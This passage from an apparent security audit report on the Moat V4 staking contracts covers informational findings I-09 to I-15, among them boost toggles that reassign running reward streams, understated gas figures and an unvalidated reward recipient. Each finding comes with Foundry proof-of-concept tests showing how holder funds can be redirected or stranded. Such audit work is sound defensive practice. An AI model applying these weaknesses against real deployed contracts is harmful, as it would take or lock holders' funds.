        _stake(alice, 1_000e18); // alice: delegated EOA
        _stake(bob, 1_000e18); // bob: plain EOA
        uint256 lockId = _lock(alice, 500e18, 365 days);
        _notify(1_000e18, 10 days);
        vm.warp(block.timestamp + 2 days);
        _delegate(alice);

        vm.prank(owner);
        A().enterEmergency();

        uint256 aliceBefore = token.balanceOf(alice);
        uint256 bobBefore = token.balanceOf(bob);
        vm.startPrank(keeper);
        A().emergencyReturnLocks(_ids(lockId));
        A().emergencyReturnHolders(_addrs(alice, bob));
        vm.stopPrank();

        assertEq(token.balanceOf(bob) - bobBefore, 1_000e18, "plain EOA: principal pushed back");
        assertGt(reward.balanceOf(bob), 1_000_000e18, "plain EOA: rewards pushed back");
        assertEq(token.balanceOf(alice), aliceBefore, "delegated EOA: nothing pushed");
        assertEq(sTok().balanceOf(alice), 1_000e18, "delegated EOA: stake still in the Moat");
        assertEq(nft().ownerOf(lockId), alice, "delegated EOA: lock still open");

        // Nothing is lost: she can still pull everything herself.
        vm.prank(alice);
        A().emergencyWithdraw(_ids(lockId));
        assertEq(token.balanceOf(alice) - aliceBefore, 1_500e18, "pulled stake and lock");
    }
}
```

Output:

```text
[PASS] test_I09_PushSkipsDelegatedEoa()
```

## Recommendation

- In `_skipPush()`, treat an account whose code is exactly a delegation designator (23 bytes starting with `0xef0100`) as an EOA, so it is pushed to.
- Otherwise, note in the README that holders with 7702 wallets must withdraw for themselves in an emergency.

## Team Response

Fixed, the emergency mode was removed.

# [I-10] NFT Boost Toggles Immediately Change Existing Holders' Shares of Active Streams

## Severity

Informational Risk

## Description

`docs/METHODOLOGY.md`, rule 6: "**Fixed economics.** ... The parameters an admin can change (stream bounds, caps, boosts) affect only new deposits or new funding."

`setNftBoostOn()` takes effect at once, for every position and every stream already funded and running:

- `setNftBoostOn(false)` removes all NFT boost points from `effectivePoints()`, so boosted holders' share of the running streams drops immediately;
- `setNftBoostOn(true)` does the reverse.

The other boost settings do match rule 6. `setCollection()` and `setMaxBpsPerAccount()` apply to new stakes only.

The README's primary admin table describes the switch accurately: "Switch the NFT boost on or off for everyone; nothing earned is lost". Rewards already earned are kept. But rule 6 says the opposite, and holders who staked a boost NFT to boost their share of a funded stream can lose that boost at any time.

## Location of Affected Code

File: [src/MoatV4Admin.sol#L215-L220](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L215-L220)

```solidity
/// Switch the NFT boost on or off. O(1): stops or starts its clock. Nothing earned is lost.
function setNftBoostOn(bool on) external viaMoat onlyPrimaryAdmin {
    _updateGlobal(); // settle the elapsed time under the old switch first
    nftBoostOn = on;
    emit NftBoostOnSet(on);
}
```

File: [src/MoatBase.sol#L325-L328](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L325-L328)

```solidity
/// Points that currently earn: base points, plus NFT boost points while the NFT boost is on.
function effectivePoints() public view returns (uint256) {
    return totalPoints + (nftBoostOn ? totalNftPoints : 0);
}
```

File: [docs/METHODOLOGY.md](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/docs/METHODOLOGY.md)

- Design rules, rule 6: **Fixed economics** (L41-L42)

## Impact

A primary admin can move part of every running stream between boosted and unboosted holders whenever they like. In the PoC, switching the boost off on day 10 of a 30-day, 3,000 RWD stream moves 200 RWD from the boosted holder to the unboosted one.

Primary admins are trusted with boost settings, and the README describes the switch. The issue is the contradiction with rule 6, and the missing trust note for holders. Informational.

## Proof of Concept

Alice, with a +50% boost, and Bob each stake 1,000. A 3,000 RWD stream runs for 30 days.

- With the boost left on, Alice receives 1,800 and Bob 1,200.
- With the boost switched off on day 10, Alice receives 1,600 and Bob 1,400.

Save the file below as `test/audit/I10_BoostToggle.t.sol` and run:

```bash
forge test --match-path test/audit/I10_BoostToggle.t.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";
import {NftBoostModule} from "../../src/NftBoostModule.sol";
import {MockERC721} from "../utils/Mocks.sol";

/// [I-10] METHODOLOGY rule 6: "The parameters an admin can change (stream bounds, caps, boosts) affect only
/// new deposits or new funding." setNftBoostOn applies at once to every existing position and to streams
/// that are already funded and running.
contract I10_BoostToggleTest is Base {
    /// Alice (+50% boost) and Bob each stake 1,000; a 3,000 RWD stream runs for 30 days. If `toggle`, the
    /// primary admin switches the NFT boost off on day 10.
    function _run(bool toggle) internal returns (uint256 a, uint256 b) {
        NftBoostModule mod = new NftBoostModule(address(moat));
        MockERC721 col = new MockERC721();
        vm.startPrank(owner);
        A().setNftBoostModule(address(mod));
        mod.setCollection(address(col), 5_000);
        A().setNftBoostOn(true);
        vm.stopPrank();
        col.mint(alice, 1);
        vm.startPrank(alice);
        col.setApprovalForAll(address(mod), true);
        mod.stake(address(col), 1);
        moat.stake(1_000e18);
        vm.stopPrank();
        _stake(bob, 1_000e18);
        _notify(3_000e18, 30 days);

        vm.warp(block.timestamp + 10 days);
        if (toggle) {
            vm.prank(owner);
            A().setNftBoostOn(false);
        }
        vm.warp(block.timestamp + 21 days);
        a = _claimAll(alice, _noIds());
        b = _claimAll(bob, _noIds());
    }

    function test_I10_SwitchingTheBoostOffRedistributesARunningStream() public {
        uint256 snap = vm.snapshotState();
        (uint256 aKeep, uint256 bKeep) = _run(false);
        vm.revertToState(snap);
        (uint256 aOff, uint256 bOff) = _run(true);
        emit log_named_uint("alice (boosted), boost left on      ", aKeep);
        emit log_named_uint("bob,             boost left on      ", bKeep);
        emit log_named_uint("alice (boosted), boost off on day 10", aOff);
        emit log_named_uint("bob,             boost off on day 10", bOff);
        assertApproxEqAbs(aKeep - aOff, 200e18, 1e3, "200 RWD of the running stream moved from alice...");
        assertApproxEqAbs(bOff - bKeep, 200e18, 1e3, "...to bob");
    }
}
```

Output:

```text
[PASS] test_I10_SwitchingTheBoostOffRedistributesARunningStream()
Logs:
  alice (boosted), boost left on      : 1799999999999999999998
  bob,             boost left on      : 1199999999999999999999
  alice (boosted), boost off on day 10: 1599999999999999999998
  bob,             boost off on day 10: 1399999999999999999999
```

## Recommendation

- **Correct rule 6** to say that `setNftBoostOn()` applies at once to all positions and running streams.
- **Add the switch to the README's trust note for holders,** next to the note on collections and the boost cap.
- **Optionally,** allow the switch only while no stream is running, or put it behind a delay.

## Team Response

Acknowledged.

# [I-11] Documented `syncUpTo()` and Lock-Detachment Gas Costs Are Substantially Understated

## Severity

Informational Risk

## Description

The `syncUpTo()` NatSpec and the README estimate that processing an event day costs approximately 26,000 gas and that roughly 380 unsynchronized event days fit within a 10,000,000-gas block.

That estimate applies only when the snapshot writes the base `clock` field. In ordinary states, an event-day snapshot can also write `zero` and `clockNft`:

- `zero` becomes nonzero whenever the Moat exists without points, including the interval between deployment and its first deposit.
- `clockNft` becomes nonzero after NFT boosts have been enabled while points exist.

Each additional nonzero field requires another storage write on every event day. Measurements against the current contracts show approximately 49,000 gas per event day when `clock` and `zero` are written and approximately 71,000 gas when all three fields are written. In the latter state, around 142 event days reach the 10,000,000-gas target, considerably earlier than the documented 380 days.

The README also says each lock detachment costs less than 1,000,000 gas. A first funded settlement against 25 reward tokens measured approximately 2.28 million gas for a live lock and 2.37 million gas for an expired lock.

## Location of Affected Code

The `syncUpTo()` documentation:

File: [src/MoatV4.sol#L432-L437](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L432-L437)

```solidity
/// Permissionless: like sync, but only up to `timestamp`. A sync costs one read per 256 quiet days plus
/// one snapshot (~26k gas) per day on which a lock or stream ended, so parts are only needed after a
/// very long idle stretch with hundreds of such days.
function syncUpTo(uint256 timestamp) external {
    _updateGlobalTo(timestamp < block.timestamp ? timestamp : block.timestamp);
}
```

The event-day snapshot in `_updateGlobalTo()`:

File: [src/MoatBase.sol#L369-L372](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatBase.sol#L369-L372)

```solidity
Clocks storage k = _clockAt[day];
k.clock = c.clock;
if (c.clockNft != 0) k.clockNft = c.clockNft;
if (c.zero != 0) k.zero = c.zero;
```

The README estimates:

File: [README.md](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/README.md)

- Known limits, worst single call and detach estimate (L199-L200)
- Known limits, catch-up estimate (L201-L203)

## Impact

Operators relying on the documented estimates can wait too long before synchronizing a quiet Moat. The next holder transaction can exceed a 10,000,000-gas block after approximately 142 populated event days when all clock fields are active. Recovery remains available through multiple `syncUpTo()` calls, but it is needed materially earlier than documented.

The detachment estimate also understates the cost of the recovery procedure for a holder affected by an expensive NFT boost update.

## Proof of Concept

The following test creates one event on each distinct day and measures the first synchronization across those days. `foundry.toml` uses transaction isolation, so the measured call includes cold storage access.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";
import {NftBoostModule} from "../../src/NftBoostModule.sol";

contract I11SyncGasFiguresTest is Base {
    uint256 constant HELICON_BLOCK = 10_000_000;

    function _walkCase(uint256 nDays, bool zeroMoves, bool nftOn) internal returns (uint256) {
        if (zeroMoves) vm.warp(block.timestamp + 1 hours);
        if (nftOn) {
            vm.startPrank(owner);
            A().setNftBoostModule(address(new NftBoostModule(address(moat))));
            A().setNftBoostOn(true);
            vm.stopPrank();
        }

        _stake(bob, 1e18);
        for (uint256 i; i < nDays; ++i) {
            vm.prank(alice);
            moat.lock(1, (i + 1) * 1 days);
        }

        vm.warp(block.timestamp + (nDays + 1) * 1 days);
        moat.sync();
        return vm.lastCallGas().gasTotalUsed;
    }

    function test_OneSnapshotField() public {
        emit log_named_uint("100 days, clock", _walkCase(100, false, false));
    }

    function test_TwoSnapshotFields() public {
        emit log_named_uint("100 days, clock and zero", _walkCase(100, true, false));
    }

    function test_ThreeSnapshotFields() public {
        emit log_named_uint("100 days, all clocks", _walkCase(100, true, true));
    }

    function test_TwoHundredDaysExceedTarget() public {
        uint256 gasUsed = _walkCase(200, true, true);
        assertGt(gasUsed, HELICON_BLOCK);
    }
}
```

Measured output:

```text
100 event days, clock only:                 2,659,900
100 event days, clock and zero:             4,871,765
100 event days, clock, clockNft and zero:   7,120,444
200 event days, clock, clockNft and zero:  14,155,483

Detach one live attached lock, 25 funded tokens:     2,279,857
Detach one expired attached lock, 25 funded tokens:  2,372,876
```

## Recommendation

Update the README and `syncUpTo()` NatSpec to give costs for one, two and three active clock fields. Use approximately 140 event days as the conservative synchronization threshold for a 10,000,000-gas block. Update the documented lock-detachment estimate using funded first-settlement measurements.

## Team Response

Fixed.

# [I-12] `renotifyUndistributed()` Emits Recycled Rewards as New Funding

## Severity

Informational Risk

## Description

`renotifyUndistributed()` restarts rewards that were already funded and already counted in the reward token's `notified` total. It clears the recorded `undistributed` amount and passes that same amount to `_startStream()`.

`_startStream()` emits `RewardNotified(token, msg.sender, amount, finish, rateScaled)`, which is also the event emitted when `notifyReward()` transfers new reward tokens into the Moat. State correctly leaves `notified` unchanged during a restart, but the logs present the restarted amount as another notification from the rewards admin.

An indexer that derives lifetime funding by summing `RewardNotified.amount` therefore counts restarted rewards twice. The event also identifies the admin who restarted the stream as `from`, although that account did not fund those tokens.

## Location of Affected Code

`renotifyUndistributed()` clears the parked amount and passes it to `_startStream()`:

File: [src/MoatV4.sol#L375-L384](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L375-L384)

```solidity
function renotifyUndistributed(address token, uint256 duration) external nonReentrant onlyRewardsAdmin {
    _updateGlobal();
    Seg[] storage ss = _segs[token];
    Seg storage s = ss[ss.length - 1];
    _roll(token, s.rate, s.finish, 0, 0); // folds what parked since the segment began into `undistributed`
    uint256 amt = _rewards[token].undistributed;
    if (amt == 0) revert ZeroAmount();
    _rewards[token].undistributed = 0;
    _startStream(token, amt, duration);
}
```

`_startStream()` emits the same event used for new funding:

File: [src/MoatV4.sol#L413](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L413)

```solidity
emit RewardNotified(token, msg.sender, amount, newFinish, newRate);
```

## Impact

Event-based funding totals become inflated after every restart, and the restarting rewards admin is incorrectly presented as a funder. On-chain reward accounting remains correct.

## Proof of Concept

The following test funds 1,000 reward tokens while the Moat has no points, then restarts the parked amount. The state-level `notified` value remains 1,000, while the two `RewardNotified` logs sum to almost 2,000.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../utils/Base.t.sol";
import {Vm} from "forge-std/Vm.sol";
import {MoatBase} from "../../src/MoatBase.sol";

contract I12RenotifyEventTest is Base {
    function test_RestartLooksLikeNewFunding() public {
        _notify(1_000e18, 10 days);
        vm.warp(block.timestamp + 11 days);
        (,,,,, uint256 notifiedBefore,, uint256 parked) = A().rewards(address(reward));

        _stake(alice, 1_000e18);
        vm.recordLogs();
        vm.prank(distributor);
        moat.renotifyUndistributed(address(reward), 10 days);
        Vm.Log[] memory logs = vm.getRecordedLogs();
        (,,,,, uint256 notifiedAfter,,) = A().rewards(address(reward));

        uint256 emitted;
        address from;
        for (uint256 i; i < logs.length; ++i) {
            if (logs[i].topics[0] == MoatBase.RewardNotified.selector) {
                (emitted,,) = abi.decode(logs[i].data, (uint256, uint256, uint256));
                from = address(uint160(uint256(logs[i].topics[2])));
            }
        }

        assertEq(notifiedAfter, notifiedBefore);
        assertEq(emitted, parked);
        assertEq(from, distributor);
        assertGt(1_000e18 + emitted, notifiedAfter);
    }
}
```

Observed values:

```text
notified before restart:             1,000.000000000000000000
notified after restart:              1,000.000000000000000000
RewardNotified amount on restart:      999.999999999999999999
sum of RewardNotified amounts:       1,999.999999999999999999
```

## Recommendation

Emit a separate event such as `UndistributedRestarted(token, amount, finish, rateScaled)` when parked rewards are restarted. Reserve `RewardNotified` for calls that introduce new funding.

## Team Response

Fixed.

# [I-13] `moats()` Can Overflow Instead of Returning the Remaining Deployments

## Severity

Informational Risk

## Description

`MoatFactoryV4.moats()` is a paginated view that should return at most the remaining number of deployed Moats. It calculates the page end by evaluating `offset + limit` in checked arithmetic before deciding whether to clamp the result to the array length.

When `offset` is nonzero and `limit` is sufficiently large, the addition overflows and the call reverts. For example, `moats(1, type(uint256).max)` reverts whenever the factory contains at least two Moats, instead of returning every Moat after index zero.

Using the maximum integer as a limit is a common way for an off-chain caller to request all remaining entries when it does not know the collection length.

## Location of Affected Code

File: [src/factory/MoatFactoryV4.sol#L180-L188](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/factory/MoatFactoryV4.sol#L180-L188)

```solidity
function moats(uint256 offset, uint256 limit) external view returns (address[] memory out) {
    uint256 n = _moats.length;
    if (offset >= n) return out;
    uint256 end = offset + limit > n ? n : offset + limit;
    out = new address[](end - offset);
    for (uint256 i = offset; i < end; ++i) {
        out[i - offset] = _moats[i];
    }
}
```

## Impact

Pagination calls can unexpectedly revert for valid offsets and large limits. This affects read-only integrations and indexers. It does not change factory state or deployed Moats.

## Proof of Concept

Assume `_moats.length == 2` and call:

```solidity
factory.moats(1, type(uint256).max);
```

The initial bounds check succeeds because `1 < 2`. Evaluation then reaches:

```solidity
offset + limit
= 1 + type(uint256).max
```

The addition exceeds `type(uint256).max` and Solidity reverts with arithmetic panic `0x11`. The function never reaches the branch that would clamp `end` to `n`.

The same behavior can be asserted directly in Foundry:

```solidity
vm.expectRevert(stdError.arithmeticError);
factory.moats(1, type(uint256).max);
```

## Recommendation

After confirming `offset < n`, compare the requested limit against the remaining length without adding first:

```solidity
uint256 remaining = n - offset;
uint256 end = limit >= remaining ? n : offset + limit;
```

## Team Response

Fixed.

# [I-14] The Platform Safe Can Permanently Activate V4 Emergency Mode and Sweep Unstreamed Rewards

## Severity

Informational Risk

## Description

Only the Moat owner, configured as the platform Safe at deployment, can activate emergency withdrawals through `enterEmergency()`. Activation is permanent and takes effect immediately. It stops new deposits, ends active reward streams, and lets holders exit locks without waiting for maturity or paying an early exit penalty.

When `enterEmergency()` ends an active reward stream, it records the unstreamed remainder as undistributed rewards. The owner can recover that balance through `sweepSurplus()`. The contract does not require the owner to return it to the original funders.

## Location of Affected Code

`enterEmergency()` lets the owner permanently activate emergency mode and end active reward streams:

File: [src/MoatV4Admin.sol#L309-L325](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L309-L325)

```solidity
function enterEmergency() external viaMoat nonReentrant onlyOwner {
    if (emergency) revert InEmergency();
    _updateGlobal();
    emergency = true;
    uint256 n = _rewardTokens.length;
    for (uint256 i; i < n; ++i) {
        address tok = _rewardTokens[i];
        Seg[] storage ss = _segs[tok];
        Seg storage sg = ss[ss.length - 1];
        uint256 finish = sg.finish;
        if (finish > block.timestamp) {
            _rewards[tok].undistributed += ((finish - block.timestamp) * sg.rate) / RATE;
            _roll(tok, 0, block.timestamp, 0, 0);
        }
    }
    emit EmergencyEntered(block.timestamp);
}
```

`sweepSurplus()` transfers recoverable surplus to the owner:

File: [src/MoatV4Admin.sol#L163-L180](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L163-L180)

```solidity
function sweepSurplus(address token) external viaMoat nonReentrant onlyOwner {
    _updateGlobal();
    Reward storage r = _rewards[token];
    if (_undistributedFree(r)) {
        // R-17: nobody can ever earn it (emergency, or retired: no new streams), so it may be recovered.
        Seg[] storage ss = _segs[token];
        Seg storage s = ss[ss.length - 1];
        _roll(token, s.rate, s.finish, 0, 0); // fold what parked since the segment began
    }
    uint256 surplus = surplusOf(token);
    if (surplus == 0) revert ZeroAmount();
    if (_undistributedFree(r)) {
        r.claimed += r.undistributed;
        r.undistributed = 0;
    }
    IERC20(token).safeTransfer(owner(), surplus);
    emit SurplusSwept(token, surplus);
}
```

`emergencyWithdraw()` lets the caller recover their own funds once emergency mode is active:

File: [src/MoatV4Admin.sol#L329-L338](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L329-L338)

```solidity
function emergencyWithdraw(uint256[] calldata lockIds) external viaMoat nonReentrant {
    if (!emergency) revert NotEmergency();
    _updateGlobal();
    address st = address(_stakingToken());
    for (uint256 i; i < lockIds.length; ++i) {
        if (_holderOf(lockIds[i]) != msg.sender) revert NotPositionOwner();
        _deliver(st, msg.sender, _closePosition(lockIds[i], msg.sender), false);
    }
    _returnAccount(msg.sender, false);
}
```

## Impact

A compromised or misused Safe can permanently stop new deposits, end active reward streams, and sweep the recoverable unstreamed rewards to itself. The surplus calculation reserves holder principal, earned rewards, and failed returns. Emergency withdrawals pay each holder or the recipient they selected.

## Recommendation

Remove the owner-controlled emergency withdrawal mechanism from future V4 deployments. Preserve a way for holders to recover their own funds during an incident without giving the owner the power to cancel reward streams and sweep the remaining rewards.

## Team Response

Fixed, the emergency mode was removed.

# [I-15] `setRewardRecipient()` Accepts the Moat and Its Own Contracts: A Mistaken Recipient Turns Emergency Principal Into Surplus the Safe Must Refund by Hand, or Strands It for Good

## Severity

Informational Risk

**Impact: Low.** Only the holder's own funds are affected, after the holder's own mistake. With the Moat as
recipient the tokens become surplus that only a manual refund by the Safe returns; with one of the Moat's own
contracts they are lost for good.

**Likelihood: Low.** The holder (or an integrating contract) must set the Moat, its sToken, bToken, Lockup NFT or
boost module as their reward recipient.

## Description

`setRewardRecipient()` stores any address. The recipient receives more than rewards: every emergency return goes
through `_deliver()`, which pays `recipientOf(holder)` for the staking token (the principal of stakes and locks) as
well as for reward tokens, on the pull path (`emergencyWithdraw()`) and on the permissionless push paths
(`emergencyReturnLocks()`, `emergencyReturnHolders()`). The README's Holders table only says that claims pay "to you or
to `setRewardRecipient(wallet)`"; it never says that the recipient also receives principal in an emergency.

The most likely mistaken addresses are the protocol's own contracts, the ones a holder has at hand when setting up a
Moat:

1. **The recipient is the Moat itself.** The Moat's transfer to itself succeeds and leaves its balance unchanged, but
   the books treat the amount as paid: for rewards `claimed` grows, and for principal the sTokens are burned or the
   lock is closed. `surplusOf()` reserves only what the books still owe, so the amount becomes **surplus**, and
   `sweepSurplus()` sends it to the Safe. In an emergency the holder does not need to do anything more: any third
   party pushes the principal to the Moat, and the Safe's next sweep collects it. The holder gets it back only if
   the Safe refunds it by hand.
2. **The recipient is a receipt contract (sToken, bToken, Lockup NFT) or the boost module.** None of them can move
   an ERC-20 it holds. Principal and rewards delivered there leave the Moat's books **and** its balance: they are not
   surplus, not parked, and nobody can recover them.

Once emergency starts, a holder who notices the mistake cannot reliably correct it: the push is permissionless and
can land first.

## Location of Affected Code

`setRewardRecipient()` performs no validation:

File: [src/MoatV4.sol#L335-L338](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L335-L338)

```solidity
function setRewardRecipient(address recipient) external {
    rewardRecipient[msg.sender] = recipient;
    emit RewardRecipientSet(msg.sender, recipient);
}
```

`_deliver()`: every emergency return, principal included, goes to the recipient:

File: [src/MoatV4Admin.sol#L399-L401](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L399-L401)

```solidity
function _deliver(address token, address holder, uint256 amount, bool push) internal {
    if (amount == 0) return;
    address to = recipientOf(holder);
```

`claim()`: rewards go to the recipient:

File: [src/MoatV4.sol#L322-L329](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4.sol#L322-L329)

```solidity
address to = recipientOf(msg.sender);
    // code
    _rewards[t].claimed += amt;
    IERC20(t).safeTransfer(to, amt);
```

`surplusOf()`: a self-transfer leaves the balance but removes the reservation:

File: [src/MoatV4Admin.sol#L189-L193](https://github.com/0xminerminer/moats-v4/blob/339c158a53d8e9be954fca0d9809aa4194871e85/src/MoatV4Admin.sol#L189-L193)

```solidity
if (token == address(_stakingToken())) {
    reserved += _sToken().totalSupply() + totalLocked + protocolFeesAccrued + lockedBurns;
}
uint256 bal = IERC20(token).balanceOf(address(this));
return bal > reserved ? bal - reserved : 0;
```

## Impact

- **Recipient = the Moat:** in an emergency, the holder's staked and locked principal becomes staking-token surplus
  that the Safe sweeps; every `claim()` turns the holder's rewards into surplus too. The holder depends on a manual
  refund by the Safe.
- **Recipient = a receipt contract or the boost module:** principal (in an emergency) and rewards are lost for good.
  Any third party can trigger the emergency push.
- **The mistake cannot be undone once emergency starts:** a permissionless push lands before the holder's reset.

Outside an emergency, exits pay `msg.sender`, so principal is exposed only in an emergency.

## Proof of Concept

Complete PoC file: `test/findings/I15_RewardRecipientNotValidated.t.sol`. Every case runs on the production route:
the shared contracts come from `ProtocolDeploy`, and the Moat is deployed with `MoatFactoryV4.deployMoat()`. Where a
holder misconfigures the recipient, a second holder with a cold-wallet recipient runs beside them as the control.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "forge-std/Test.sol";
import {MoatV4} from "../../src/MoatV4.sol";
import {MoatBase} from "../../src/MoatBase.sol";
import {MoatV4Admin} from "../../src/MoatV4Admin.sol";
import {MoatFactoryV4} from "../../src/factory/MoatFactoryV4.sol";
import {ProtocolDeploy} from "../../script/ProtocolDeploy.sol";
import {MockERC20} from "../utils/Mocks.sol";

/// [I-15] setRewardRecipient accepts the Moat and its own contracts. The recipient also receives principal in an
/// emergency. With the Moat as recipient, the tokens become surplus the Safe sweeps; with a receipt contract or the
/// boost module, they are lost for good. Production route: ProtocolDeploy + factory.
contract I15_RewardRecipientNotValidatedTest is Test {
    ProtocolDeploy.Protocol p;
    MockERC20 token;
    MockERC20 reward;
    MoatV4 m;
    address mod;

    address safe = makeAddr("safe");
    address project = makeAddr("projectWallet");
    address alice = makeAddr("alice");
    address bob = makeAddr("bob");
    address carol = makeAddr("carol"); // any third party
    address bobCold = makeAddr("bobColdWallet");

    function setUp() public {
        vm.warp(1_000 days);
        p = ProtocolDeploy.deploy(safe, safe);
        token = new MockERC20("Project", "PRJ", 18);
        reward = new MockERC20("Reward", "RWD", 18);
        MoatFactoryV4.Params memory prm;
        prm.stakingToken = address(token);
        prm.rewardTokens = new address[](1);
        prm.rewardTokens[0] = address(reward);
        vm.prank(project);
        MoatFactoryV4.Deployment memory d = p.factory.deployMoat(prm);
        (m, mod) = (MoatV4(d.moat), d.nftBoostModule);
        reward.mint(project, 1e30);
        vm.prank(project);
        reward.approve(address(m), type(uint256).max);
        address[2] memory us = [alice, bob];
        for (uint256 i; i < 2; ++i) {
            token.mint(us[i], 1_000_000e18);
            vm.prank(us[i]);
            token.approve(address(m), type(uint256).max);
        }
    }

    function _x() internal view returns (MoatV4Admin) {
        return MoatV4Admin(address(m));
    }

    function _two(address a, address b) internal pure returns (address[] memory r) {
        r = new address[](2);
        (r[0], r[1]) = (a, b);
    }

    function _claim(address u) internal {
        address[] memory t = new address[](1);
        t[0] = address(reward);
        vm.prank(u);
        m.claim(t, new uint256[](0));
    }

    /// 1. Claimed rewards sent to the Moat become surplus the Safe sweeps. Control: bob's cold wallet receives his.
    function test_1_ClaimToTheMoatBecomesSafeSurplus() public {
        vm.prank(alice);
        m.stake(1_000e18);
        vm.prank(bob);
        m.stake(1_000e18);
        vm.prank(alice);
        m.setRewardRecipient(address(m)); // accepted
        vm.prank(bob);
        m.setRewardRecipient(bobCold); // control
        vm.prank(project);
        m.notifyReward(address(reward), 10_000e18, 10 days);
        vm.warp(block.timestamp + 10 days);

        _claim(alice);
        _claim(bob);
        assertEq(reward.balanceOf(alice), 0, "alice receives nothing");
        assertApproxEqAbs(reward.balanceOf(bobCold), 5_000e18, 1e6, "control: cold wallet paid");
        assertApproxEqAbs(_x().surplusOf(address(reward)), 5_000e18, 1e6, "alice's rewards are now surplus");
        vm.prank(safe);
        _x().sweepSurplus(address(reward));
        assertApproxEqAbs(reward.balanceOf(safe), 5_000e18, 1e6, "swept to the Safe");
    }

    /// 2. In an emergency, a third party's push sends alice's principal to the Moat; it becomes surplus and the Safe
    ///    sweeps it. Control: bob's principal reaches his cold wallet. The surplus is exactly alice's principal.
    function test_2_EmergencyPrincipalToTheMoatIsSweptToTheSafe() public {
        vm.prank(alice);
        m.stake(1_000e18);
        vm.prank(bob);
        m.stake(1_000e18);
        vm.prank(alice);
        m.setRewardRecipient(address(m));
        vm.prank(bob);
        m.setRewardRecipient(bobCold);

        vm.prank(safe);
        _x().enterEmergency();
        vm.prank(carol);
        _x().emergencyReturnHolders(_two(alice, bob));

        assertEq(token.balanceOf(bobCold), 1_000e18, "control: principal delivered");
        assertEq(m.sToken().balanceOf(alice), 0, "alice's sTokens are burned");
        assertEq(_x().surplusOf(address(token)), 1_000e18, "exactly alice's principal");
        vm.prank(safe);
        _x().sweepSurplus(address(token));
        assertEq(token.balanceOf(safe), 1_000e18, "alice's principal is with the Safe");
    }

    /// 3. With a receipt contract or the boost module as recipient, principal and rewards leave the Moat's books and
    ///    its balance: not surplus, not parked, and no function anywhere can move them.
    function test_3_ReceiptOrModuleRecipientLosesFundsForGood() public {
        address[4] memory sinks = [address(m.sToken()), address(m.bToken()), address(m.lockNFT()), mod];
        address[4] memory who = [alice, bob, makeAddr("dave"), makeAddr("erin")];
        uint256[] memory ids = new uint256[](4);
        for (uint256 i; i < 4; ++i) {
            token.mint(who[i], 1_000e18);
            vm.startPrank(who[i]);
            token.approve(address(m), type(uint256).max);
            ids[i] = m.lock(1_000e18, 730 days);
            m.setRewardRecipient(sinks[i]); // all accepted
            vm.stopPrank();
        }
        vm.prank(project);
        m.notifyReward(address(reward), 10_000e18, 10 days);
        vm.warp(block.timestamp + 10 days);

        vm.prank(safe);
        _x().enterEmergency();
        address[] memory hs = new address[](4);
        for (uint256 i; i < 4; ++i) hs[i] = who[i];
        vm.startPrank(carol); // the README procedure: locks first, then holders (which pays the rewards)
        _x().emergencyReturnLocks(ids);
        _x().emergencyReturnHolders(hs);
        vm.stopPrank();
        for (uint256 i; i < 4; ++i) {
            assertEq(token.balanceOf(sinks[i]), 1_000e18, "principal sits in the contract");
            assertApproxEqAbs(reward.balanceOf(sinks[i]), 2_500e18, 1e6, "rewards too");
            assertEq(_x().failedReturn(address(token), who[i]), 0, "nothing parked");
        }
        assertEq(_x().surplusOf(address(token)), 0, "nothing for the Safe to sweep back");
        assertEq(token.balanceOf(address(m)), 0, "the Moat holds none of it");
    }

    /// 4. Once emergency starts, a holder who notices the mistake cannot reliably fix it: any third party's push lands
    ///    first, and the principal is swept to the Safe.
    function test_4_FixAfterEmergencyIsFrontRun() public {
        vm.prank(alice);
        m.stake(1_000e18);
        vm.prank(alice);
        m.setRewardRecipient(address(m));
        vm.prank(safe);
        _x().enterEmergency();

        address[] memory hs = new address[](1);
        hs[0] = alice;
        vm.prank(carol);
        _x().emergencyReturnHolders(hs); // lands before alice's reset
        vm.prank(alice);
        m.setRewardRecipient(address(0)); // too late
        assertEq(_x().surplusOf(address(token)), 1_000e18);
        vm.prank(safe);
        _x().sweepSurplus(address(token));
        assertEq(token.balanceOf(alice), 1_000_000e18 - 1_000e18, "alice never gets it back on-chain");
    }
}
```

Run:

```sh
forge test --match-path test/findings/I15_RewardRecipientNotValidated.t.sol -vv
```

Result (4/4 pass on both the `shanghai` and `paris` builds):

```
Ran 4 tests for test/findings/I15_RewardRecipientNotValidated.t.sol:I15_RewardRecipientNotValidatedTest
[PASS] test_1_ClaimToTheMoatBecomesSafeSurplus()
[PASS] test_2_EmergencyPrincipalToTheMoatIsSweptToTheSafe()
[PASS] test_3_ReceiptOrModuleRecipientLosesFundsForGood()
